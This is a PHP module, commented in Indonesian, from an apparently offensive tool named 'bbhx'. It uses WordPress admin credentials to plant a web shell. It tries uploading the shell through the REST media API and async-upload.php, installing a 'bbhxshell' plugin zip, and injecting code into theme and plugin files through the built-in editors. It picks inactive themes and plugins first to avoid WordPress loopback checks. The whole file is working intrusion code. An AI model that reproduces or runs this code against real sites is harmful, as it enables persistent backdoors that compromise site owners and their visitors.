<?php
/**
 * bbhx — login
 * strategi pasca-login: REST media upload, plugin zip upload, theme/plugin editor
 *
 * Pecahan dari bbhx.php (monolith). Di-require oleh bbhx.php.
 */

// ------------------------------------------------------------------ strategi 2..5: butuh kredensial
function try_rest_media(Http $h, $shellName) {
    $nonce = get_rest_nonce($h);
    $body = (string) file_get_contents(local_shell_file());
    $headers = [
        'Content-Type: application/octet-stream',
        'Content-Disposition: attachment; filename="' . $shellName . '"',
    ];
    if ($nonce) $headers[] = 'X-WP-Nonce: ' . $nonce;
    $r = $h->request($h->u('/?rest_route=/wp/v2/media'), $body, null, $headers);
    $j = json_decode($r['body'], true);
    if (is_array($j) && !empty($j['source_url'])) return $j['source_url'];
    if (is_array($j) && !empty($j['link'])) return $j['link'];
    dbg('rest media: ' . substr(trim((string) ($j['message'] ?? $r['body'])), 0, 160));
    return null;
}

function try_async_upload(Http $h, $shellName) {
    $files = [
        'async-upload' => new CURLFile(local_shell_file(), 'application/octet-stream', $shellName),
        'name'         => $shellName,
        'htmlupload'   => '',
        'post_id'      => '0',
    ];
    $r = $h->request($h->u('/wp-admin/async-upload.php'), null, $files);
    if ($r['code'] === 200) {
        $j = json_decode($r['body'], true);
        if (is_array($j) && !empty($j['url'])) return $j['url'];
        if (preg_match('#(https?://[^\s"\']*uploads/[^\s"\']*' . preg_quote($shellName, '#') . ')#i', $r['body'], $m)) return $m[1];
    }
    dbg('async-upload: code ' . $r['code']);
    return null;
}

function try_plugin_upload(Http $h) {
    $g = $h->request($h->u('/wp-admin/plugin-install.php?tab=upload'));
    if ($g['code'] !== 200) return null;
    $page = parse_editor_page($g['body']);
    $files = $page['fields']; // _wpnonce, _wp_http_referer, dst
    $files['pluginzip'] = new CURLFile(plugin_zip_file(), 'application/zip', 'bbhx_plugin.zip');
    $files['install-plugin-submit'] = 'Install Now';
    $r = $h->request($h->u('/wp-admin/update.php?action=upload-plugin'), null, $files);
    if ($r['code'] === 200 && !has($r['body'], 'wp-upload-form')) {
        return $h->u('/wp-content/plugins/bbhxshell/bbhxshell.php');
    }
    dbg('plugin upload: code ' . $r['code']);
    return null;
}

function parse_editor_page($html) {
    $fields = [];
    if (preg_match_all('/<input[^>]*type=["\']hidden["\'][^>]*>/i', $html, $m)) {
        foreach ($m[0] as $tag) {
            $name = null; $value = '';
            if (preg_match('/name=["\']([^"\']+)["\']/i', $tag, $nm)) $name = $nm[1];
            if (preg_match('/value=["\']([^"\']*)["\']/i', $tag, $vm)) $value = $vm[1];
            if ($name !== null && $name !== '') $fields[$name] = $value;
        }
    }
    $content = null;
    if (preg_match('/<textarea[^>]+name=["\']newcontent["\'][^>]*>(.*?)<\/textarea>/s', $html, $m)) {
        $content = html_entity_decode($m[1], ENT_QUOTES, 'UTF-8');
    }
    return ['fields' => $fields, 'content' => $content];
}

/** daftar tema dari dropdown <select name="theme"> di theme-editor.php: [slug => selected?] */
function parse_theme_select($html) {
    $themes = [];
    if (preg_match('/<select[^>]+name=["\']theme["\'][^>]*>(.*?)<\/select>/is', $html, $m)) {
        if (preg_match_all('/<option[^>]*value=["\']([^"\']+)["\'][^>]*>/i', $m[1], $mm, PREG_SET_ORDER)) {
            foreach ($mm as $o) $themes[$o[1]] = (bool) preg_match('/\bselected\b/i', $o[0]);
        }
    }
    return $themes;
}

/** daftar file editable sebuah tema dari sidebar #templateside: [file => true] */
function parse_theme_files($html, $theme) {
    $files = [];
    if (preg_match_all('/theme-editor\.php\?([^"\'<>]+)/i', $html, $m)) {
        foreach ($m[1] as $qs) {
            $qs = html_entity_decode($qs, ENT_QUOTES, 'UTF-8');
            parse_str($qs, $q);
            if (isset($q['theme'], $q['file']) && $q['theme'] === $theme && $q['file'] !== '') $files[$q['file']] = true;
        }
    }
    return array_keys($files);
}

function try_theme_editor(Http $h, array $fallbackThemes = []) {
    // halaman default: cari semua tema yang bisa diedit + tema aktif (selected)
    $base = $h->request($h->u('/wp-admin/theme-editor.php'));
    if ($base['code'] !== 200) return null;
    $themes = parse_theme_select($base['body']);
    if (!$themes) { foreach ($fallbackThemes as $t) $themes[$t] = false; }
    if (!$themes) return null;
    // tema non-aktif dulu: edit tema aktif memicu loopback check WP (lambat / bisa rollback)
    $inactive = []; $active = [];
    foreach ($themes as $t => $sel) { if ($sel) $active[] = $t; else $inactive[] = $t; }
    $order = array_merge($inactive, $active);
    $prio = ['404.php' => 1, 'index.php' => 2, 'header.php' => 3, 'footer.php' => 4, 'single.php' => 5, 'page.php' => 6, 'archive.php' => 7, 'search.php' => 8, 'comments.php' => 9];
    $fallbackFiles = ['404.php', 'index.php', 'header.php', 'footer.php', 'single.php', 'page.php', 'functions.php'];

    foreach ($order as $theme) {
        $tr = $h->request($h->u('/wp-admin/theme-editor.php?theme=' . urlencode($theme)));
        if ($tr['code'] !== 200) { dbg("theme editor: gagal buka tema $theme"); continue; }
        $files = parse_theme_files($tr['body'], $theme);
        if (!$files) $files = $fallbackFiles;
        $files = array_values(array_filter($files, function ($f) { return preg_match('/\.php$/i', $f); }));
        if (!$files) { dbg("theme editor: tema $theme tidak punya file php editable"); continue; }
        usort($files, function ($a, $b) use ($prio) {
            $pa = $prio[basename($a)] ?? 50; $pb = $prio[basename($b)] ?? 50;
            return $pa === $pb ? strlen($a) <=> strlen($b) : $pa <=> $pb;
        });
        foreach ($files as $file) {
            $r = $h->request($h->u('/wp-admin/theme-editor.php?theme=' . urlencode($theme) . '&file=' . rawurlencode($file)));
            if ($r['code'] !== 200) { dbg("theme editor: $theme/$file code " . $r['code']); continue; }
            $page = parse_editor_page($r['body']);
            if ($page['content'] === null || empty($page['fields'])) continue;
            $loaded = $page['fields']['file'] ?? '';
            if ($loaded !== $file) { dbg("theme editor: $theme/$file tidak sesuai (loaded: $loaded)"); continue; }
            if (($page['fields']['theme'] ?? '') !== $theme) continue;
            $postFields = $page['fields'];
            $postFields['newcontent'] = inject_snippet($page['content']);
            $postFields['submit'] = 'Update File';
            $post = $h->request($h->u('/wp-admin/theme-editor.php'), http_build_query($postFields));
            if ($post['code'] === 200) {
                dbg("theme editor: $theme/$file OK");
                return $h->u('/wp-content/themes/' . $theme . '/' . $file);
            }
            dbg("theme editor $theme/$file: POST code " . $post['code']);
        }
    }
    return null;
}

function try_plugin_editor(Http $h) {
    $r = $h->request($h->u('/wp-admin/plugins.php'));
    if ($r['code'] !== 200) return null;
    $actives = []; $others = [];
    if (preg_match_all('/<tr\b([^>]*)>/i', $r['body'], $m)) {
        foreach ($m[1] as $attrs) {
            if (preg_match('/data-plugin=["\']([^"\']+)["\']/i', $attrs, $pm)) {
                if (preg_match('/\bactive\b/i', $attrs)) $actives[] = $pm[1];
                else $others[] = $pm[1];
            }
        }
    }
    // plugin non-aktif dulu: save plugin aktif memicu loopback check WP (100s / rollback kalau loopback gagal)
    foreach ([$others, $actives] as $group) {
        $pages = [];
        foreach ($group as $main) {
            $r2 = $h->request($h->u('/wp-admin/plugin-editor.php?plugin=' . urlencode($main)));
            if ($r2['code'] !== 200) continue;
            $len = strlen($r2['body']);
            if ($len > 700000) { dbg("plugin editor: skip $main (file besar, $len bytes)"); continue; }
            $pages[$main] = ['len' => $len, 'body' => $r2['body']];
        }
        uasort($pages, function ($a, $b) { return $a['len'] <=> $b['len']; });
        foreach ($pages as $main => $p) {
            $page = parse_editor_page($p['body']);
            if ($page['content'] === null || empty($page['fields'])) continue;
            if (($page['fields']['plugin'] ?? '') !== $main) { dbg("plugin editor: $main tidak sesuai (loaded: " . ($page['fields']['plugin'] ?? '?') . ")"); continue; }
            $postFields = $page['fields'];
            $postFields['newcontent'] = inject_snippet($page['content']);
            $postFields['submit'] = 'Update File';
            $post = $h->request($h->u('/wp-admin/plugin-editor.php'), http_build_query($postFields));
            if ($post['code'] === 200) {
                dbg("plugin editor: $main OK");
                return $h->u('/wp-content/plugins/' . $main);
            }
            dbg("plugin editor $main: POST code " . $post['code']);
        }
    }
    return null;
}


